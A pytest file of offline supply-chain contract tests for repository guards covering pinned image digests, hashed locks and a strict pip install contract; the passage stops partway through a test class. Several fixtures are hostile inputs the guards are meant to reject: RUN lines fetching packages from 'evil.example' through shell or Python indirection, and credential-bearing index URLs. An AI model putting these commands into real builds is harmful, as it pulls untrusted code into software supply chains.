"""ADR-0016 Increment 4 Stage 0 Work Package 0D: supply-chain contract tests.

Offline, synthetic-fixture tests for the strengthened repository
validators in ``scripts/candidate_production_guards.py``:

- immutable digest pinning for every application base image;
- complete hashed dependency locks for every application image;
- Dockerfile install contract (``--require-hashes`` + ``--only-binary``);
- assessment semantics (worktree evidence only, never candidate-bound);
- cross-platform evidence (AMD64 + ARM64 recorded offline);
- candidate-publication workflow compatibility with the locked inputs.

Committed tests validate recorded inputs offline. Live registry and
package-index resolution belong to bounded generation steps, not to these
tests: no network, Docker, or registry access is made here.
"""

from __future__ import annotations

import json
import re
from pathlib import Path

import pytest
import yaml

from scripts import candidate_production_guards as guards
from scripts import candidate_publication as publication

REPO_ROOT = Path(__file__).resolve().parent.parent

# Independently anchored governance literals (copied, not imported) so the
# tests do not merely repeat implementation constants.
ANCHORED_REFERENCE = (
    "python:3.12-slim@sha256:"
    "5b5fe805d367f8f5a359ded6ab2652b7f9a206453ee6ee789c0045ba6ec15016"
)
ANCHORED_INDEX_DIGEST = (
    "sha256:5b5fe805d367f8f5a359ded6ab2652b7f9a206453ee6ee789c0045ba6ec15016"
)
ANCHORED_AMD64_CHILD = (
    "sha256:4a68d3169325c47e1bafbb86425220f03fbdff6f079a419e8d39407183288217"
)
ANCHORED_ARM64_CHILD = (
    "sha256:d85015f061f0c189e6cc615135bf107d344b9eedcfaaf9d13c45aca0377c6a35"
)
ANCHORED_SERVICES = (
    "orchestrator",
    "worker",
    "research_agent",
    "analysis_agent",
)

HASH_A = "ab" * 32
HASH_B = "cd" * 32

GOOD_LOCK = (
    "pkg-a==1.0 \\\n"
    f"    --hash=sha256:{HASH_A}\n"
    "pkg-b==2.0 \\\n"
    f"    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
)

GOOD_RUN = (
    "RUN python -m pip install --no-cache-dir "
    "--require-hashes --only-binary :all: -r requirements.lock\n"
)

GOOD_DIRECT = "pkg-a==1.0\n"


def make_repo(
    base: Path,
    *,
    from_overrides: dict[str, str] | None = None,
    run_overrides: dict[str, str] | None = None,
    lock_overrides: dict[str, str] | None = None,
    direct_overrides: dict[str, str] | None = None,
    extra_dockerfiles: dict[str, str] | None = None,
    extra_locks: dict[str, str] | None = None,
    skip_services: tuple[str, ...] = (),
) -> Path:
    """Build a synthetic services tree under ``base`` and return it."""
    from_overrides = from_overrides or {}
    run_overrides = run_overrides or {}
    lock_overrides = lock_overrides or {}
    direct_overrides = direct_overrides or {}
    for service in ANCHORED_SERVICES:
        if service in skip_services:
            continue
        directory = base / "services" / service
        directory.mkdir(parents=True, exist_ok=True)
        from_ref = from_overrides.get(service, ANCHORED_REFERENCE)
        run = run_overrides.get(service, GOOD_RUN)
        (directory / "Dockerfile").write_text(
            f"FROM {from_ref}\n"
            "WORKDIR /app\n"
            f"COPY services/{service}/requirements.lock .\n"
            f"{run}",
            encoding="utf-8",
        )
        (directory / "requirements.lock").write_text(
            lock_overrides.get(service, GOOD_LOCK), encoding="utf-8"
        )
        (directory / "requirements.txt").write_text(
            direct_overrides.get(service, GOOD_DIRECT), encoding="utf-8"
        )
    for relative, body in (extra_dockerfiles or {}).items():
        path = base / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
    for relative, body in (extra_locks or {}).items():
        path = base / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
    return base


def governed_constants_match_anchored_evidence() -> None:
    assert guards.GOVERNED_BASE_REFERENCE == ANCHORED_REFERENCE
    assert guards.GOVERNED_BASE_INDEX_DIGEST == ANCHORED_INDEX_DIGEST
    assert guards.GOVERNED_AMD64_CHILD_DIGEST == ANCHORED_AMD64_CHILD
    assert guards.GOVERNED_ARM64_CHILD_DIGEST == ANCHORED_ARM64_CHILD
    assert tuple(guards.GOVERNED_APP_SERVICES) == ANCHORED_SERVICES
    assert guards.GOVERNED_LOCK_FILENAME == "requirements.lock"


# --- bases -------------------------------------------------------------------


class TestGovernedConstants:
    def test_governed_reference_matches_anchored_registry_evidence(self) -> None:
        governed_constants_match_anchored_evidence()

    def test_all_four_expected_dockerfiles_pass(self) -> None:
        evidence = guards.validate_application_base_images(REPO_ROOT)
        assert evidence["dockerfiles"] == [
            f"services/{service}/Dockerfile" for service in ANCHORED_SERVICES
        ]
        assert evidence["reference"] == ANCHORED_REFERENCE
        assert evidence["index_digest"] == ANCHORED_INDEX_DIGEST

    def test_synthetic_governed_tree_passes(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        evidence = guards.validate_application_base_images(repo)
        assert evidence["reference"] == ANCHORED_REFERENCE

    def test_missing_digest_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={"worker": "python:3.12-slim"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_malformed_digest_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={"worker": "python:3.12-slim@sha256:nothex"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_wrong_repository_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={
                "worker": f"alpine:3.20@{ANCHORED_INDEX_DIGEST}",
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_unexpected_semantic_tag_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={
                "worker": f"python:3.13-slim@{ANCHORED_INDEX_DIGEST}",
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_dockerfiles_disagree_on_index_digest_fails(
        self, tmp_path: Path
    ) -> None:
        other = "sha256:" + "12" * 32
        repo = make_repo(
            tmp_path,
            from_overrides={"research_agent": f"python:3.12-slim@{other}"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_arch_child_digest_fails_where_common_index_required(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={
                "worker": f"python:3.12-slim@{ANCHORED_AMD64_CHILD}",
            },
        )
        with pytest.raises(guards.GuardError, match="child"):
            guards.validate_application_base_images(repo)

    def test_additional_unpinned_dockerfile_fails(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            extra_dockerfiles={
                "services/sidecar/Dockerfile": "FROM python:3.12-slim\n",
            },
        )
        with pytest.raises(guards.GuardError, match="ungoverned"):
            guards.validate_application_base_images(repo)

    def test_multistage_unpinned_stage_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            f"FROM {ANCHORED_REFERENCE} AS base\n"
            "FROM python:3.12-slim AS final\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_missing_expected_dockerfile_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path, skip_services=("analysis_agent",))
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)

    def test_variable_expanded_from_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={"worker": "${BASE_IMAGE}"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)


# --- locks -------------------------------------------------------------------


class TestDependencyLocks:
    def test_fully_hashed_exact_locks_pass(self) -> None:
        evidence = guards.validate_service_dependency_locks(REPO_ROOT)
        assert set(evidence["locks"]) == set(ANCHORED_SERVICES)
        for service in ANCHORED_SERVICES:
            assert evidence["locks"][service]["requirements"] >= 1
            assert evidence["locks"][service]["hashes"] >= 1

    def test_synthetic_lock_passes(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        evidence = guards.validate_service_dependency_locks(repo)
        assert evidence["locks"]["worker"]["requirements"] == 2

    def test_range_requirement_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": f"pkg-a>=1.0 \\\n    --hash=sha256:{HASH_A}\n"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_missing_hash_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": "pkg-a==1.0\n"},
        )
        with pytest.raises(guards.GuardError, match="unhashed"):
            guards.validate_service_dependency_locks(repo)

    def test_non_sha256_hash_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": f"pkg-a==1.0 \\\n    --hash=sha512:{HASH_A}\n"
            },
        )
        with pytest.raises(guards.GuardError, match="unsupported hash"):
            guards.validate_service_dependency_locks(repo)

    def test_malformed_hash_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": "pkg-a==1.0 \\\n    --hash=sha256:xyz\n"},
        )
        with pytest.raises(guards.GuardError, match="[Mm]alformed hash"):
            guards.validate_service_dependency_locks(repo)

    def test_unhashed_transitive_dependency_fails(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": (
                    f"pkg-a==1.0 \\\n    --hash=sha256:{HASH_A}\n"
                    "pkg-transitive==9.9\n"
                )
            },
        )
        with pytest.raises(guards.GuardError, match="unhashed"):
            guards.validate_service_dependency_locks(repo)

    def test_editable_requirement_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": "-e ./local-pkg\n"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_vcs_requirement_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": "pkg-a @ git+https://example.invalid/pkg-a.git@1.0\n"
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_local_path_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": "./wheels/pkg-a-1.0-py3-none-any.whl\n"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_unbounded_url_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": "https://example.invalid/pkg-a-1.0-py3-none-any.whl\n"
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_conflicting_duplicate_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": (
                    f"pkg-a==1.0 \\\n    --hash=sha256:{HASH_A}\n"
                    f"pkg-a==2.0 \\\n    --hash=sha256:{HASH_B}\n"
                )
            },
        )
        with pytest.raises(guards.GuardError, match="[Cc]onflicting"):
            guards.validate_service_dependency_locks(repo)

    def test_missing_lock_file_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        (repo / "services" / "worker" / "requirements.lock").unlink()
        with pytest.raises(guards.GuardError):
            guards.validate_service_dependency_locks(repo)

    def test_unexpected_lock_file_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            extra_locks={"services/worker/extra.lock": GOOD_LOCK},
        )
        with pytest.raises(guards.GuardError, match="ungoverned"):
            guards.validate_service_dependency_locks(repo)

    def test_continuation_syntax_parses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={
                "worker": (
                    f"pkg-a==1.0 \\\n    --hash=sha256:{HASH_A} \\\n"
                    f"    --hash=sha256:{HASH_B}\n"
                )
            },
        )
        evidence = guards.validate_service_dependency_locks(repo)
        assert evidence["locks"]["worker"]["requirements"] == 1
        assert evidence["locks"]["worker"]["hashes"] == 2

    def test_environment_markers_are_rejected_deterministically(
        self, tmp_path: Path
    ) -> None:
        marked = (
            f"pkg-a==1.0; python_version >= '3.12' \\\n    --hash=sha256:{HASH_A}\n"
        )
        repo = make_repo(tmp_path, lock_overrides={"worker": marked})
        with pytest.raises(guards.GuardError, match="[Mm]arker"):
            guards.validate_service_dependency_locks(repo)


# --- dockerfiles ---------------------------------------------------------------


class TestDockerfileInstallContract:
    def test_repo_dockerfiles_pass(self) -> None:
        evidence = guards.validate_dockerfile_install_contract(REPO_ROOT)
        assert evidence["dockerfiles"] == [
            f"services/{service}/Dockerfile" for service in ANCHORED_SERVICES
        ]
        assert evidence["installer"] == "python -m pip"

    def test_missing_require_hashes_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            run_overrides={
                "worker": (
                    "RUN python -m pip install --no-cache-dir "
                    "--only-binary :all: -r requirements.lock\n"
                )
            },
        )
        with pytest.raises(guards.GuardError, match="require-hashes"):
            guards.validate_dockerfile_install_contract(repo)

    def test_missing_only_binary_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            run_overrides={
                "worker": (
                    "RUN python -m pip install --no-cache-dir "
                    "--require-hashes -r requirements.lock\n"
                )
            },
        )
        with pytest.raises(guards.GuardError, match="only-binary"):
            guards.validate_dockerfile_install_contract(repo)

    def test_wrong_lock_file_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            run_overrides={
                "worker": (
                    "RUN python -m pip install --no-cache-dir "
                    "--require-hashes --only-binary :all: "
                    "-r requirements.txt\n"
                )
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)

    def test_alternate_ungoverned_pip_install_fails(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            run_overrides={
                "worker": (
                    "RUN pip install --no-cache-dir -r requirements.lock\n"
                )
            },
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)

    def test_implicit_pip_upgrade_fails(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            run_overrides={
                "worker": (
                    "RUN python -m pip install --upgrade pip\n" + GOOD_RUN
                )
            },
        )
        with pytest.raises(guards.GuardError, match="[Uu]pgrade"):
            guards.validate_dockerfile_install_contract(repo)


# --- assessment ----------------------------------------------------------------


class TestSupplyChainAssessment:
    def _satisfied(self) -> guards.SupplyChainAssessment:
        return guards.assess_supply_chain(
            repo_root=REPO_ROOT,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )

    def test_satisfied_assessment_still_disclaims_candidate_authority(
        self,
    ) -> None:
        assessment = self._satisfied()
        assert assessment.satisfied["base-image digest pinning"] is True
        assert assessment.satisfied["locked Python dependencies"] is True
        assert assessment.blocks_mutation is False
        assert "advisory worktree" in assessment.detail
        assert "candidate-bound" in assessment.detail

    def test_unsatisfied_assessment_blocks_mutation(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            from_overrides={"worker": "python:3.12-slim"},
        )
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["base-image digest pinning"] is False
        assert assessment.blocks_mutation is True
        assert "unsatisfied" in assessment.detail

    def test_repair_remains_replacement_candidate_work(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            lock_overrides={"worker": "pkg-a==1.0\n"},
        )
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["locked Python dependencies"] is False
        assert assessment.blocks_mutation is True
        assert assessment.repair_requires_new_candidate is True
        assert "replacement candidate" in assessment.detail
        assert "not candidate acceptance" in assessment.detail


# --- cross-platform --------------------------------------------------------------


class TestCrossPlatformEvidence:
    def test_registry_evidence_records_both_native_targets(self) -> None:
        governed_constants_match_anchored_evidence()
        evidence = guards.validate_application_base_images(REPO_ROOT)
        assert evidence["index_media_type"] == (
            "application/vnd.oci.image.index.v1+json"
        )
        assert evidence["amd64_child_digest"] == ANCHORED_AMD64_CHILD
        assert evidence["arm64_child_digest"] == ANCHORED_ARM64_CHILD
        assert (
            evidence["amd64_child_digest"] != evidence["arm64_child_digest"]
        )

    def test_repo_locks_cover_both_native_platforms(self) -> None:
        evidence = guards.validate_artifact_evidence(REPO_ROOT)
        assert evidence["services"] == sorted(ANCHORED_SERVICES)
        document = json.loads(
            (
                REPO_ROOT / "supply-chain-evidence" / "lock-artifacts.json"
            ).read_text(encoding="utf-8")
        )
        for service in ANCHORED_SERVICES:
            parsed = guards._parse_lock_file(
                REPO_ROOT / "services" / service / "requirements.lock"
            )
            for name, info in parsed.items():
                platforms = {
                    record["platform"]
                    for record in document["records"]
                    if record["service"] == service
                    and record["package"] == name
                    and record["version"] == info["version"]
                }
                assert platforms, f"{service}/{name}: no artifact records"
                assert "universal/any" in platforms or (
                    {"linux/amd64", "linux/arm64/v8"} <= platforms
                ), f"{service}/{name}: {sorted(platforms)}"
                for record in document["records"]:
                    if (
                        record["service"] == service
                        and record["package"] == name
                    ):
                        assert "aarch64" in record["filename"] or (
                            "x86_64" in record["filename"]
                        ) or record["filename"].endswith("-any.whl"), (
                            f"{service}/{name}: platform class not derived "
                            "from filename tags"
                        )

    def test_lock_files_are_canonically_serialized(self) -> None:
        for service in ANCHORED_SERVICES:
            path = REPO_ROOT / "services" / service / "requirements.lock"
            parsed = guards._parse_lock_file(path)
            names = sorted(parsed)
            assert list(parsed) == names, f"{service}: lock is not sorted"
            for name, info in parsed.items():
                assert info["hashes"] == sorted(info["hashes"]), (
                    f"{service}/{name}: hashes are not sorted"
                )


# --- workflow --------------------------------------------------------------------


class TestWorkflowCompatibility:
    @staticmethod
    def _workflow() -> dict:
        document = yaml.safe_load(
            (REPO_ROOT / ".github" / "workflows" / "candidate-publish.yml")
            .read_text(encoding="utf-8")
        )
        document["on"] = document.pop(True, document.get("on"))
        return document

    def test_publication_maps_exactly_the_governed_services(self) -> None:
        assert set(publication.DOCKERFILES) == set(ANCHORED_SERVICES)
        assert set(publication.DOCKERFILES.values()) == {
            f"services/{service}/Dockerfile" for service in ANCHORED_SERVICES
        }

    def test_native_build_matrix_covers_both_arches_from_one_commit(
        self,
    ) -> None:
        workflow = self._workflow()
        build = workflow["jobs"]["build"]
        assert build["needs"] == "select"
        matrix = build["strategy"]["matrix"]
        assert sorted(matrix["arch"]) == ["amd64", "arm64"]
        assert build["env"]["SOURCE_COMMIT"] == "${{ github.sha }}"

    def test_dry_run_remains_default_and_non_publishing(self) -> None:
        workflow = self._workflow()
        inputs = workflow["on"]["workflow_dispatch"]["inputs"]
        assert inputs["dry_run"]["default"] is True
        for job_name in ("publish", "smoke", "bundle", "carrier"):
            assert "dry_run" in workflow["jobs"][job_name]["if"]

    def test_no_acceptance_or_deployment_authority_in_workflow(self) -> None:
        workflow = self._workflow()
        text = (
            REPO_ROOT / ".github" / "workflows" / "candidate-publish.yml"
        ).read_text(encoding="utf-8")
        for token in ("release/acceptances", "production-lock"):
            assert token not in text, token
        for job_name, job in workflow["jobs"].items():
            permissions = job.get("permissions") or {}
            assert "deployments" not in permissions, job_name
            assert "actions" not in permissions, job_name


# --- F-01 direct-to-lock ---------------------------------------------------------


class TestDirectToLockBinding:
    def test_real_direct_files_bind_to_real_locks(self) -> None:
        evidence = guards.validate_direct_to_lock_binding(REPO_ROOT)
        assert set(evidence["services"]) == set(ANCHORED_SERVICES)
        assert evidence["services"]["orchestrator"]["bound"] == [
            "fastapi",
            "uvicorn[standard]",
            "redis",
        ]
        assert "mcp" in evidence["services"]["worker"]["bound"]
        assert "mcp" in evidence["services"]["research_agent"]["bound"]

    def test_exact_direct_pin_matches(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        evidence = guards.validate_direct_to_lock_binding(repo)
        assert evidence["services"]["worker"]["bound"] == ["pkg-a"]

    def test_exact_direct_pin_mismatch_refuses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a==2.0\n"},
        )
        with pytest.raises(guards.GuardError, match="resolves to"):
            guards.validate_direct_to_lock_binding(repo)

    def test_ranged_lower_bound_passes(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=1.0\n"},
        )
        assert guards.validate_direct_to_lock_binding(repo)

    def test_ranged_upper_bound_inside_passes(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=1.0,<2.0\n"},
        )
        assert guards.validate_direct_to_lock_binding(repo)

    def test_below_lower_bound_refuses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=9.0\n"},
        )
        with pytest.raises(guards.GuardError, match="below required"):
            guards.validate_direct_to_lock_binding(repo)

    def test_at_excluded_upper_bound_refuses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=1.0,<1.0\n"},
        )
        with pytest.raises(guards.GuardError, match="excluded"):
            guards.validate_direct_to_lock_binding(repo)

    def test_above_upper_bound_refuses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=0.1,<0.9\n"},
        )
        with pytest.raises(guards.GuardError, match="excluded"):
            guards.validate_direct_to_lock_binding(repo)

    def test_missing_direct_refuses(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-ghost==1.0\n"},
        )
        with pytest.raises(guards.GuardError, match="missing from lock"):
            guards.validate_direct_to_lock_binding(repo)

    def test_changed_direct_with_stale_lock_refuses(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=9.0\n"},
        )
        with pytest.raises(guards.GuardError):
            guards.validate_direct_to_lock_binding(repo)
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["locked Python dependencies"] is False
        assert assessment.blocks_mutation is True

    def test_normalized_names_match(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "Pkg_A==1.0\n"},
        )
        evidence = guards.validate_direct_to_lock_binding(repo)
        assert evidence["services"]["worker"]["bound"] == ["pkg-a"]

    def test_malformed_direct_refuses(self, tmp_path: Path) -> None:
        for bad in ("pkg-a~=1.0\n", "pkg-a\n", "pkg-a==1.0.*\n"):
            repo = make_repo(tmp_path, direct_overrides={"worker": bad})
            with pytest.raises(guards.GuardError):
                guards.validate_direct_to_lock_binding(repo)

    def test_marker_syntax_refused(self, tmp_path: Path) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a==1.0; python_version > '3.8'\n"},
        )
        with pytest.raises(guards.GuardError, match="[Mm]arker"):
            guards.validate_direct_to_lock_binding(repo)

    def test_url_and_editable_direct_refused(self, tmp_path: Path) -> None:
        for bad in (
            "pkg-a @ https://example.invalid/pkg-a-1.0-py3-none-any.whl\n",
            "-e ./local-pkg\n",
            "-r other.txt\n",
        ):
            repo = make_repo(tmp_path, direct_overrides={"worker": bad})
            with pytest.raises(guards.GuardError):
                guards.validate_direct_to_lock_binding(repo)


# --- F-02 adversarial source/trust -----------------------------------------------


HOSTILE_URL = "https://user:pass@example.invalid/index"

PIP_PREAMBLE = (
    "RUN python -m pip install --no-cache-dir "
    "--require-hashes --only-binary :all: -r requirements.lock"
)


def _hostile_repo(tmp_path: Path, run: str) -> Path:
    return make_repo(tmp_path, run_overrides={"worker": run + "\n"})


class TestPipSourceTrustRefusal:
    @pytest.mark.parametrize(
        "option",
        [
            "--index-url",
            "--extra-index-url",
            "--trusted-host",
            "--find-links",
            "--no-index",
            "--no-check-certificate",
        ],
    )
    def test_each_prohibited_long_option_fails(
        self, tmp_path: Path, option: str
    ) -> None:
        repo = _hostile_repo(tmp_path, f"{PIP_PREAMBLE} {option} {HOSTILE_URL}")
        with pytest.raises(guards.GuardError, match="prohibited") as excinfo:
            guards.validate_dockerfile_install_contract(repo)
        assert option in str(excinfo.value)
        assert "example.invalid" not in str(excinfo.value)
        assert "user:pass" not in str(excinfo.value)

    def test_option_equals_form_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(
            tmp_path, f"{PIP_PREAMBLE} --index-url={HOSTILE_URL}"
        )
        with pytest.raises(guards.GuardError, match="--index-url"):
            guards.validate_dockerfile_install_contract(repo)

    def test_separated_option_value_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(
            tmp_path, f"{PIP_PREAMBLE} --trusted-host example.invalid"
        )
        with pytest.raises(guards.GuardError, match="--trusted-host"):
            guards.validate_dockerfile_install_contract(repo)

    def test_short_index_option_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(tmp_path, f"{PIP_PREAMBLE} -i {HOSTILE_URL}")
        with pytest.raises(guards.GuardError, match="-i"):
            guards.validate_dockerfile_install_contract(repo)

    def test_short_find_links_option_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(tmp_path, f"{PIP_PREAMBLE} -f ./wheels")
        with pytest.raises(guards.GuardError, match="-f"):
            guards.validate_dockerfile_install_contract(repo)

    def test_pip_config_mutation_fails(self, tmp_path: Path) -> None:
        for run in (
            "RUN pip config set global.index-url https://example.invalid",
            "RUN python -m pip config set global.index-url https://x.invalid",
        ):
            repo = _hostile_repo(tmp_path, run)
            with pytest.raises(guards.GuardError, match="[Cc]onfig"):
                guards.validate_dockerfile_install_contract(repo)

    @pytest.mark.parametrize(
        "name",
        [
            "PIP_INDEX_URL",
            "PIP_EXTRA_INDEX_URL",
            "PIP_TRUSTED_HOST",
            "PIP_CONFIG_FILE",
        ],
    )
    def test_env_source_names_fail(self, tmp_path: Path, name: str) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8")
            + f"ENV {name}={HOSTILE_URL}\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError, match=name):
            guards.validate_dockerfile_install_contract(repo)

    def test_arg_source_name_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8") + "ARG PIP_INDEX_URL\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError, match="PIP_INDEX_URL"):
            guards.validate_dockerfile_install_contract(repo)

    def test_pip_config_file_copy_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8")
            + "COPY pip.conf /etc/pip.conf\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError, match="[Cc]onfig"):
            guards.validate_dockerfile_install_contract(repo)

    def test_alternate_pip_install_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(
            tmp_path,
            "RUN pip install --no-cache-dir --require-hashes "
            "--only-binary :all: -r requirements.lock",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)

    def test_variable_expanded_install_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(
            tmp_path,
            "RUN python -m pip install --no-cache-dir --require-hashes "
            "--only-binary :all: -r $LOCK_FILE",
        )
        with pytest.raises(guards.GuardError, match="[Vv]ariable"):
            guards.validate_dockerfile_install_contract(repo)

    def test_exact_approved_install_passes(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        evidence = guards.validate_dockerfile_install_contract(repo)
        assert evidence["dockerfiles"][1] == "services/worker/Dockerfile"

    def test_unrelated_base_env_still_passes(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            "ENV APP_ENV=test\n"
            + worker.read_text(encoding="utf-8")
            + "ENV PYTHONDONTWRITEBYTECODE=1\n",
            encoding="utf-8",
        )
        assert guards.validate_dockerfile_install_contract(repo)


def _repo_with_extra_run(tmp_path: Path, extra_run: str) -> Path:
    """Synthetic repo with the approved install plus one extra RUN line."""
    repo = make_repo(tmp_path)
    worker = repo / "services" / "worker" / "Dockerfile"
    worker.write_text(
        worker.read_text(encoding="utf-8") + extra_run + "\n",
        encoding="utf-8",
    )
    return repo


USERADD_RUN = (
    "RUN groupadd --system --gid 10001 app && useradd --system --uid 10001 "
    "--gid app --home-dir /nonexistent --shell /usr/sbin/nologin app"
)

FIND_RUN = (
    "RUN find /app/contracts /app/src -type d -exec chmod 0750 {} + && "
    "find /app/contracts /app/src -type f -exec chmod 0640 {} +"
)


class TestRunAllowlistIndirection:
    @pytest.mark.parametrize(
        "run",
        [
            'RUN sh -c "pip install --index-url https://evil.example pkg"',
            (
                'RUN /bin/sh -c "python -m pip install '
                '--index-url https://evil.example pkg"'
            ),
            'RUN bash -c "pip install --index-url https://evil.example pkg"',
            'RUN /bin/bash -c "pip install --index-url https://evil.example"',
            'RUN env sh -c "pip install --index-url https://evil.example"',
        ],
    )
    def test_shell_interpreter_indirection_fails(
        self, tmp_path: Path, run: str
    ) -> None:
        repo = _hostile_repo(tmp_path, run)
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    @pytest.mark.parametrize(
        "run",
        [
            (
                'RUN python -c "import subprocess; '
                'subprocess.run([\'pip\', \'install\', \'pkg\'])"'
            ),
            'RUN python3 -c "import os; os.system(\'pip install pkg\')"',
            'RUN /usr/local/bin/python -c "import pip"',
        ],
    )
    def test_python_evaluator_indirection_fails(
        self, tmp_path: Path, run: str
    ) -> None:
        repo = _hostile_repo(tmp_path, run)
        with pytest.raises(guards.GuardError, match="evaluator indirection"):
            guards.validate_dockerfile_install_contract(repo)

    def test_unapproved_python_module_fails(self, tmp_path: Path) -> None:
